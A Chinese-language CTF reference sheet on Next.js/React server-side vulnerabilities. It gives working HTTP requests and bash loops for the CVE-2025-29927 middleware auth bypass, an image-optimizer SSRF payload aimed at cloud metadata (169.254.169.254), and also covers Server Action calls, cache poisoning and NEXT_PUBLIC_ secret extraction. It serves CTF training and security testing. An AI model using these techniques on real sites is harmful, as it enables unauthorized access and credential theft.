---
title: CTF Web - Next.js / React 服务端漏洞
categories: ["web"]
topics:
  - Next.js 指纹
  - CVE-2025-29927
  - middleware 鉴权绕过
  - Server Actions
  - RSC 反序列化
  - 图片优化器 SSRF
  - rewrites 滥用
  - NEXT_PUBLIC_ 泄露
  - 缓存投毒
  - 源码泄露
signals:
  - Next.js
  - __NEXT_DATA__
  - middleware
  - x-middleware-subrequest
  - RSC
  - server action
  - /_next/image
  - CVE-2025-29927
  - NEXT_PUBLIC_
  - _next/static
  - pages/_middleware
  - buildId
  - app router
  - source map
load_when: 页面含 __NEXT_DATA__ 或 /_next/static，需要判 Next.js 版本、试 CVE-2025-29927 越权、打图片优化器 SSRF 或 Server Action 时。
---

# CTF Web - Next.js / React 服务端漏洞

> **适用版本**: Next.js 11–15.2, React 18/19, App Router 与 Pages Router, self-hosted `next start` 与 `output: standalone`
> **最后更新**: 2026-11-29
> **覆盖**: 指纹与版本、CVE-2025-29927、middleware 鉴权、Server Actions/RSC、图片优化器、rewrites、缓存投毒、源码泄露
> **参考**: Vercel 安全公告 GHSA-f82v-jwr5-mffw, Datadog Security Labs, zhero-web-sec, Next.js 官方文档

---

## Table of Contents
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
  - [指纹与版本识别](#指纹与版本识别)
  - [CVE-2025-29927 middleware 绕过](#cve-2025-29927-middleware-绕过)
  - [middleware 鉴权模式与绕过](#middleware-鉴权模式与绕过)
  - [Server Actions 与 RSC](#server-actions-与-rsc)
  - [图片优化器与 SSRF](#图片优化器与-ssrf)
  - [rewrites/redirects 与环境变量](#rewritesredirects-与环境变量)
  - [API Route 注入与缓存投毒](#api-route-注入与缓存投毒)
  - [源码泄露与版本工具](#源码泄露与版本工具)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

Next.js 题的三个关键判断：**Router 类型（Pages/App）、版本是否在 29927 区间、middleware 是否承担鉴权**。三者决定后续全部路线。

1. `<script id="__NEXT_DATA__" type="application/json">` → Pages Router（11–14 常见），App Router 也会带。
2. `/_next/static/<buildId>/_buildManifest.js`、`/_next/static/chunks/*.js`、`/_next/image?url=`。
3. 响应头 `x-powered-by: Next.js`（未关闭时存在）、`x-nextjs-cache`、`x-nextjs-prerender`、`cache-control: s-maxage=31536000`（静态化）。
4. RSC：带 `RSC: 1` 或 `?_rsc=` 请求，返回 `text/x-component` 与 `__next_f.push`。
5. middleware 痕迹：`x-middleware-rewrite`、`x-middleware-next`、`x-middleware-set-cookie` 响应头。
6. 版本线索：`x-nextjs-stale-time`、错误页 `Next.js` 版本字符串、`/_next/webpack-hmr`（dev）、`package.json` 泄露。

| 现象 | 推断 | 下一步 |
|------|------|--------|
| `__NEXT_DATA__` 的 `buildId` 与 `/_next/static/<id>/` 一致 | Pages Router | 抓 `_buildManifest.js` 列路由 |
| `x-middleware-*` 头 | 有 middleware | 试 29927 头绕过 |
| `text/x-component` | App Router + RSC | 找 Server Action ID |

---

## 核心知识点

### 指纹与版本识别

| 目标 | 请求 | 产出 |
|------|------|------|
| Build ID | 首页 `__NEXT_DATA__` 的 `buildId` | 拼静态资源路径 |
| 路由清单 | `/_next/static/<buildId>/_buildManifest.js` | 全部页面路径 |
| 源码 | `/_next/static/chunks/*.js.map`、`/.next/`、`/.next/BUILD_ID` | 业务逻辑 |

`_buildManifest.js` 是明文 JS 数组，App Router 的等价物是 `app-build-manifest.json`（若可读）。`x-powered-by` 常被 `poweredByHeader: false` 关掉，**没有这个头不代表不是 Next.js**。

### CVE-2025-29927 middleware 绕过

`middleware.ts` 在 Next.js 内部通过一个子请求递归执行，递归深度由请求头 `x-middleware-subrequest` 标记。如果该头已包含当前 middleware 的名字，框架认为「已在处理中」而**跳过执行**——外部可直接伪造这个头。

| 受影响版本 | 修复版本 |
|------------|----------|
| < 12.3.5 | 12.3.5 |
| 13.x < 13.5.9 | 13.5.9 |
| 14.x < 14.2.25 | 14.2.25 |
| 15.x < 15.2.3 | 15.2.3 |

```http
GET /admin HTTP/1.1
Host: target
x-middleware-subrequest: middleware
```

取值取决于 middleware 文件位置：根目录 `middleware`，`src/` 下 `src/middleware`，老 Pages 项目 `pages/_middleware`。**15.x 的 `MAX_RECURSION_DEPTH=5`**，需要把名字重复五次：

```http
x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware
```

利用条件（缺一不可）：目标是自托管 `next start` 或 `output: standalone`；鉴权写在 middleware 里；版本在区间内。Vercel/Netlify 托管与静态导出不走这条路径，不受影响。判定方法：先不带 Cookie 访问受保护路由，得 307/302 到登录页；再加头，若 200 且返回页面内容即命中。

### middleware 鉴权模式与绕过

```ts
// middleware.ts
export function middleware(req: NextRequest) {
  const token = req.cookies.get("session")?.value;
  if (!token) return NextResponse.redirect(new URL("/login", req.url));
}
export const config = { matcher: ["/admin/:path*", "/api/private/:path*"] };
```

| 弱点 | 绕过 |
|------|------|
| `matcher` 漏掉路径 | 找 `/api/*`、`/admin`（无斜杠）、`/_next/data/*` 平行入口 |
| 依赖 `req.nextUrl.pathname` | `//admin`、`/admin/../admin`、`%2f` 编码差异 |
| 只在 `NODE_ENV=production` 生效 | 开发模式直接访问 |
| 用 `x-forwarded-*` 判断来源 | 伪造 `X-Forwarded-For: 127.0.0.1` |

### Server Actions 与 RSC

Server Action 是编译期生成的函数，客户端通过 `Next-Action: <id>` 头调用：

```http
POST / HTTP/1.1
Host: target
Next-Action: 7f8a9b3c4d5e6f
Content-Type: multipart/form-data; boundary=x

--x
Content-Disposition: form-data; name="1"

{"arg":"value"}
--x--
```

Action ID 从客户端 chunk 里找：`grep -o '"[0-9a-f]\{40,\}"' *.js` 或搜 `createServerReference`。有了 ID 就能在未授权状态调用任何 action——**如果 action 内部没有二次鉴权，middleware 就是唯一防线**（与 29927 组合）。

RSC 载荷是 `__next_f.push([1,"..."])` 的序列化流，服务端用 React 的 Flight 协议解析。风险不在反序列化本身，而在业务把 RSC props 传给 `JSON.parse`/`superjson`/`devalue` 后再 `eval` 或拼 SQL。

**CVE-2024-34351**（GHSA-fr5h-rqp8-mj6g，2024-05）：Server Action 里 `redirect()` 会依据 `Host` 头拼回调地址，攻击者改 `Host` 为自己的服务器即可诱导服务端发起请求（SSRF），并可能窃取 action 的响应。触发条件：存在会 redirect 的 action + 反向代理允许改 Host。

### 图片优化器与 SSRF

```http
GET /_next/image?url=https%3A%2F%2Fexample.com%2Fa.png&w=640&q=75 HTTP/1.1
Host: target
```

`/_next/image` 用 `sharp` 拉取 `url` 并转码。默认只允许同源相对路径；一旦 `next.config.js` 里配了宽松的 `images.remotePatterns`（`hostname: '**'`、`0.0.0.0/0` 之类），就变成 SSRF：

```
/_next/image?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F&w=64&q=75
```

即使不能直接回显，也可以靠「响应时间/状态码（500 vs 200）/缓存」做盲判。`dangerouslyAllowSVG: true` 时还能上传带脚本的 SVG 造成存储型 XSS（同源）。注意 `url` 必须是绝对 URL 或符合 `remotePatterns` 的域名，编码用 `%3A%2F%2F`；过渡渲染的 `w` 超出 `deviceSizes` 会被拒。

### rewrites/redirects 与环境变量

```js
// next.config.js
module.exports = {
  async rewrites() { return [{ source: "/api/:p*", destination: "http://internal:8080/:p*" }] },
  async redirects() { return [{ source: "/old", destination: "/new", permanent: true }] },
};
```

| 配置 | 滥用 |
|------|------|
| `rewrites` 到内网 | 通过公开路径访问内部服务（SSRF 的静态版） |
| `redirects` 目标可控 | 开放重定向；`destination` 拼参数时更危险 |
| `basePath` | 鉴权 matcher 未含 basePath，路径拼接错位 |
| `trailingSlash` | `/admin` 与 `/admin/` 行为不一致，绕过 matcher |

`NEXT_PUBLIC_` 前缀的变量在构建时**内联进客户端 bundle**，任何 `NEXT_PUBLIC_SECRET` 都是公开的。提取：

```bash
for f in $(curl -s http://target/ | grep -o '/_next/static/chunks/[^"]*\.js'); do
  curl -s "http://target$f" | grep -o 'NEXT_PUBLIC_[A-Z0-9_]*' ; done | sort -u
```

### API Route 注入与缓存投毒

App Router 的 `route.ts` / Pages 的 `pages/api/*.ts` 是普通 Node 函数，注入面与 Express 类似：

| 位置 | 风险 |
|------|------|
| `req.nextUrl.searchParams` → SQL | 拼接查询 |
| `req.json()` 的 `__proto__` | 原型污染（旧版 `Object.assign`） |
| `params.id` 直接拼文件路径 | 路径穿越 |
| `cookies().get()` 信任 | 越权 |

缓存投毒：Next.js 的 ISR/Data Cache 用 URL + 部分头做 key。若 CDN 忽略 `Cookie`/`RSC`/`Next-Router-State-Tree`，可把「带攻击者身份渲染的页面」缓存给所有人：

```http
GET /profile HTTP/1.1
Cookie: session=<attacker>
RSC: 1
```

### 源码泄露与版本工具

| 路径 | 内容 |
|------|------|
| `/.next/BUILD_ID` | buildId |
| `/.next/server/pages/index.js` | 服务端编译产物（含源码片段） |
| `/.next/server/app/page.js` | App Router 产物 |
| `/_next/static/chunks/<name>.js.map` | source map，可直接还原 TS 源码 |
| `/package.json`、`/yarn.lock` | 依赖与精确版本 |

`productionBrowserSourceMaps: true` 时 `.map` 可访问，`source-map` 工具或浏览器 DevTools 直接还原；`.next` 目录被静态服务暴露是 CTF 常见配置错误。拿到 `package.json` 即可对 CVE；拿不到就用行为指纹——`x-middleware-subrequest` 是否生效、图片优化器是否接受绝对 URL、RSC 是否存在。

---

## 攻击链与解题流程

**Step 1 定性**：看 `__NEXT_DATA__`、`/_next/static`、`x-powered-by`；带 `RSC: 1` 判断 Router；抓 `_buildManifest.js` 列路由。

**Step 2 判版本**：`package.json`/`.next`/错误页；不行就按行为试 29927 与图片优化器。

**Step 3 找鉴权面**：`/admin`、`/dashboard`、`/api/private`，观察 307 与 `x-middleware-*`。

**Step 4 越权**：

```bash
curl -s -o /dev/null -w '%{http_code}\n' http://target/admin
curl -s -H 'x-middleware-subrequest: middleware' http://target/admin | head -c 200
```

15.x 把值重复五次再试。

**Step 5 拿 flag**：读 `/flag`、走内部 API、或 SSRF 打元数据（见 `web-cloud-metadata.md`）。

| 现象 | 原因 | 处理 |
|------|------|------|
| 加头仍 307 | 版本已修复或非自托管 | 换 matcher 绕过 |
| action 返回 500 | ID 错或参数格式不对 | 用浏览器抓真实请求体 |
| 图片 400 | url 不在 remotePatterns | 换同源路径或相对路径 |

---

## 常见变体与绕过

- **middleware 在 `src/`**：头值用 `src/middleware`；Pages 老项目用 `pages/_middleware`。
- **多层 middleware**：15.x 的递归深度限制导致要重复 5 次，值与目录层级相关，可枚举。
- **中间件改写（rewrite）**：`x-middleware-rewrite` 指向内网 service，可直接当 SSRF 用。

---

## 工具与脚本模板

**29927 批量验证**：

```bash
U=http://target/admin
for v in middleware src/middleware pages/_middleware \
         middleware:middleware:middleware:middleware:middleware; do
  code=$(curl -s -o /dev/null -w '%{http_code}' -H "x-middleware-subrequest: $v" "$U")
  echo "$code  $v"; done
```

**提取 chunk 与变量**：

```bash
curl -s http://target/ | grep -o '__NEXT_DATA__.*' | head -c 500
for f in $(curl -s http://target/ | grep -o '/_next/static/[^"]*\.js' | sort -u); do
  curl -s "http://target$f" | grep -oE 'NEXT_PUBLIC_[A-Z0-9_]+|"[0-9a-f]{40,}"' ; done | sort -u
```


---

## 易错点与验证

1. 没有 `x-powered-by` 就否定 Next.js——该头常被关闭，以 `__NEXT_DATA__` 为准。
2. `__NEXT_DATA__` 只说明 Pages Router，App Router 用 `__next_f`，两者 payload 不通用。
3. 29927 的版本判断靠 `package.json`，`x-powered-by` 不含版本号。
4. 15.x 只发一次 `middleware` 无效，必须重复到递归深度。
5. `/_next/image` 默认拒绝绝对 URL，先确认 `remotePatterns` 是否宽松。
6. Server Action 的 ID 是构建期哈希，重启/重新构建会变，别缓存太久的 ID。

验证顺序：路由可达（200 非 307）→ 越权有效（返回后台内容）→ 深入点（action/SSRF/注入）→ flag。

---

## 进阶方向

- **RSC 反序列化**：Flight 协议本身不执行代码，但业务用 `devalue`/`superjson` 解析客户端数据时可能触发原型污染。
- **middleware 与 CDN 组合**：边缘缓存 key 不含 `x-middleware-subrequest` 时，可缓存「已越权」的响应给所有人。
- **React Server Components 的 `use server`**：任何导出函数都可能被当 action 调用，审计 `"use server"` 文件比 fuzz 更快。

---

## 参考来源

- [Vercel — Next.js Middleware Auth Bypass (GHSA-f82v-jwr5-mffw)](https://github.com/vercel/next.js/security/advisories/GHSA-f82v-jwr5-mffw) — 访问于 2026-11-29
- [Datadog Security Labs — Next.js middleware auth bypass (CVE-2025-29927)](https://securitylabs.datadoghq.com/articles/nextjs-middleware-auth-bypass/) — 访问于 2026-11-29
- [zhero-web-sec — Next.js and the corrupt middleware](https://zhero-web-sec.github.io/research-and-things/nextjs-and-the-corrupt-middleware) — 访问于 2026-11-29
- [DataDog — security-labs-pocs CVE-2025-29927](https://github.com/DataDog/security-labs-pocs/tree/main/proof-of-concept-exploits/nextjs-cve-2025-29927) — 访问于 2026-11-29
- [NVD — CVE-2024-34351](https://nvd.nist.gov/vuln/detail/cve-2024-34351) — 访问于 2026-11-29
- [Next.js Docs — Middleware](https://nextjs.org/docs/app/building-your-application/routing/middleware) — 访问于 2026-11-29
- [Next.js Docs — Image Component](https://nextjs.org/docs/app/api-reference/components/image) — 访问于 2026-11-29
- [Next.js Docs — Environment Variables](https://nextjs.org/docs/app/building-your-application/configuring/environment-variables) — 访问于 2026-11-29
